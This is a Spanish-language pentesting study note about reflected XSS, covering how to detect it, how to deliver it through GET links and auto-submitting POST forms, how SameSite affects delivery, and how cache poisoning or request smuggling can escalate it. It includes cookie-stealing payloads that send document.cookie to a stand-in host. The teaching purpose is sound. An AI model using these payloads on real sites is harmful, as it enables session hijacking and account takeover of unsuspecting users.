---
tags:
  - Web/Red-Team
  - Pentesting/Explotacion
  - XSS
Descripción: "El payload viaja en la petición y vuelve en la respuesta sin persistir, así que su valor lo decide el vector de entrega, no la inyección"
Fecha de actualización: 2026-12-11
Nota previa: "[[01 - XSS Almacenado]]"
Nota siguiente: "[[03 - XSS basado en DOM]]"
Area: "[[XSS.base|XSS]]"
---
<mark style="background: #ADCCFFA6;">El `Reflected XSS` ocurre cuando la entrada llega al servidor y vuelve **reflejada** en la respuesta inmediata sin codificar</mark>, sin que se almacene en ningún sitio. Es típico de mensajes de error, resultados de búsqueda y confirmaciones que repiten lo que escribiste.

Técnicamente es el tipo más sencillo. Operativamente plantea un problema que el [[01 - XSS Almacenado|almacenado]] no tiene y que determina por completo su valor: <mark style="background: #FF5582A6;">si el payload no persiste, ¿cómo llega al navegador de la víctima?</mark> Un reflejado sin vector de entrega creíble es una curiosidad; con el vector adecuado vale lo mismo que un almacenado.

# Identificarlo

Sobre una aplicación que responde `Task 'test' could not be added.` —reflejando el `test` del parámetro—, el sondeo habitual:

```html
<script>alert(window.origin)</script>
```

El `alert` salta y en el código fuente se ve el payload dentro del mensaje:

```html
<div style="padding-left:25px">Task '<script>alert(window.origin)</script>' could not be added.</div>
```

Si vuelves a cargar la página sin el parámetro, el error desaparece y no ejecuta nada: <mark style="background: #FFB8EBA6;">no persiste</mark>. Ese es el criterio que lo distingue del almacenado.

> [!info]+ El navegador ya no te ayuda (ni te estorba)
> Durante años Chrome traía el **XSS Auditor**, un filtro que detectaba payloads reflejados y bloqueaba la respuesta; Edge tenía su propio XSS Filter, y existía la cabecera `X-XSS-Protection` para controlarlo. <mark style="background: #FFB8EBA6;">Todo eso está muerto</mark>: Chrome retiró el XSS Auditor en la versión 78 (2019) porque generaba falsos positivos y era en sí mismo una fuente de vulnerabilidades (se podía abusar para suprimir scripts legítimos), Edge siguió el mismo camino y Firefox nunca lo implementó. `X-XSS-Protection` es hoy **no estándar y deprecada**: los navegadores actuales la ignoran. Consecuencias prácticas: <mark style="background: #ADCCFFA6;">un reflejado que en 2015 habría sido bloqueado por el navegador hoy ejecuta sin trabas</mark>, y encontrar `X-XSS-Protection: 1; mode=block` en una respuesta no es una defensa — es un indicador de que las cabeceras de seguridad llevan años sin revisarse. La defensa real es [[04 - Content Security Policy (CSP)|CSP]]. Fuente: [MDN — X-XSS-Protection](https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/X-XSS-Protection).

# El problema de la entrega

<mark style="background: #FFB86CA6;">El vector depende de cómo viaja el parámetro</mark>, y lo compruebas en la pestaña **Network** de las DevTools (`CTRL+Shift+I`) o en el proxy.

## Parámetro en `GET`

El caso cómodo: los parámetros van en la URL, así que la URL **es** el exploit. Basta que la víctima la abra.

```text
https://target.htb/index.php?task=%3Cscript%3Efetch('//x.yz/?c='%2Bdocument.cookie)%3C/script%3E
```

El payload se envía URL-encodeado para que el enlace no se rompa ni resulte obviamente sospechoso. Dos matices que importan:

- <mark style="background: #ADCCFFA6;">Las cookies `SameSite=Lax` —el valor por defecto en Chrome desde 2020— **sí** viajan en una navegación de nivel superior por `GET`</mark>. Es decir: si la víctima hace clic en tu enlace, llega autenticada. `Lax` no rompe este vector.
- Los acortadores y los redirectores abiertos del propio dominio objetivo sirven para disimular el enlace; un [[00 - Introducción a Open Redirect|open redirect]] en el dominio legítimo es el envoltorio ideal porque el enlace que ve la víctima pertenece al sitio en el que confía.

## Parámetro en `POST`

Los datos van en el cuerpo, así que no caben en una URL. Hace falta una página intermedia controlada por ti con un formulario que se auto-envíe al cargar:

```html
<form action="https://target.htb/index.php" method="POST" id="f">
  <input type="hidden" name="task" value="&lt;script&gt;fetch('//x.yz/?c='+document.cookie)&lt;/script&gt;">
</form>
<script>document.getElementById('f').submit()</script>
```

> [!warning]+ `SameSite=Lax` sí rompe este vector
> Aquí está la diferencia que mucha gente mezcla. <mark style="background: #FF5582A6;">`SameSite=Lax` permite la cookie en navegaciones top-level por `GET`, pero **no** en peticiones `POST` cross-site</mark>. Si la explotación necesita que la víctima llegue autenticada (robar su sesión, actuar en su nombre), un reflejado que solo acepta `POST` queda muy limitado contra un navegador moderno. Comprueba el atributo `SameSite` de la cookie de sesión **antes** de montar el exploit: decide si el hallazgo es explotable o solo teórico. El detalle de `SameSite` y sus bypass está en [[05 - Bypass de SameSite y defensas de cabecera]].

# Quitarle la interacción: cuando un reflejado vale como un almacenado

Esto es lo que diferencia el triaje de un junior del de alguien con experiencia. El reflejado se paga menos **porque exige interacción de la víctima**. Hay tres formas de eliminar ese requisito, y cualquiera de ellas reclasifica el hallazgo.

## Envenenamiento de caché

Si la respuesta que contiene tu reflejo es **cacheable** y el parámetro que lo provoca no forma parte de la clave de caché, la caché guarda la versión contaminada y <mark style="background: #FFB86CA6;">la sirve a todos los usuarios que pidan esa URL, sin que nadie haga clic en nada</mark>. El reflejado pasa a ser, en efecto, almacenado —en la CDN en lugar de en la base de datos—. Es el camino que convierte un `low` en un `critical`, y la razón por la que conviene mirar siempre las cabeceras `Cache-Control`, `Age` y `X-Cache` de la respuesta donde encuentras el reflejo. Detalle en [[01 - Introducción a Web Cache Poisoning]].

## El reflejo en una cabecera

Un reflejo que solo ocurre en una cabecera de petición (`X-Forwarded-Host`, `Referer`, `User-Agent`) parece inexplotable: <mark style="background: #FFB8EBA6;">no puedes hacer que el navegador de la víctima envíe cabeceras arbitrarias</mark>. Pero si esa respuesta se cachea, tú envías la cabecera una vez y la caché distribuye el resultado. Es el patrón de *unkeyed input* de la nota anterior, y transforma el hallazgo más inútil del catálogo en uno masivo.

## Request smuggling

Con una desincronización entre el proxy frontal y el back-end puedes **prefijar** la petición del siguiente usuario con la tuya, de modo que su respuesta contenga tu payload reflejado. No hay interacción ni caché de por medio: el servidor le entrega tu XSS directamente. Ver [[06 - Introducción a HTTP Request Smuggling]].

> [!important]+ La pregunta que hay que hacerse ante todo reflejado
> No es "¿ejecuta?" sino <mark style="background: #8000E1A6;">"¿puedo hacer que ejecute en alguien que no haya hecho clic en nada?"</mark>. Las tres vías anteriores son la respuesta, y las tres se comprueban con una petición y una mirada a las cabeceras de respuesta. Si ninguna aplica, el reflejado sigue siendo un hallazgo legítimo pero su severidad depende del realismo del pretexto que puedas construir — y eso es lo que tienes que argumentar en el informe, no esconder.

# El reflejo múltiple y la codificación parcial

Un último detalle operativo que ahorra mucho tiempo: un mismo parámetro reflejado suele aparecer **varias veces** en la respuesta, y no siempre con el mismo tratamiento. Es habitual que el desarrollador aplique `htmlspecialchars` en el cuerpo de la página y olvide el reflejo del `<title>`, el del atributo `value` del formulario que repite la búsqueda, o el del bloque `<script>` que guarda el término para la analítica.

<mark style="background: #FF5582A6;">Busca todas las apariciones de tu canario, no la primera</mark>, y analiza cada una con el [[04 - Contextos de inyección y el parser HTML|modelo de contextos]]: basta que una esté sin codificar y en un contexto ejecutable.

El tercer tipo ni siquiera llega al servidor: se procesa entero en el navegador, lo que cambia tanto la detección como las defensas aplicables. Es el [[03 - XSS basado en DOM]].

> [!info]+ Fuentes de referencia
> - [PortSwigger — Reflected XSS](https://portswigger.net/web-security/cross-site-scripting/reflected)
> - [MDN — `Set-Cookie` SameSite](https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/Set-Cookie#samesitesamesite-value) — qué permite `Lax` exactamente.
> - [MDN — X-XSS-Protection](https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/X-XSS-Protection) — cabecera no estándar y deprecada.
> - [PortSwigger Research — Practical Web Cache Poisoning](https://portswigger.net/research/practical-web-cache-poisoning) (James Kettle) — el *unkeyed input* que weaponiza el reflejo en cabecera.
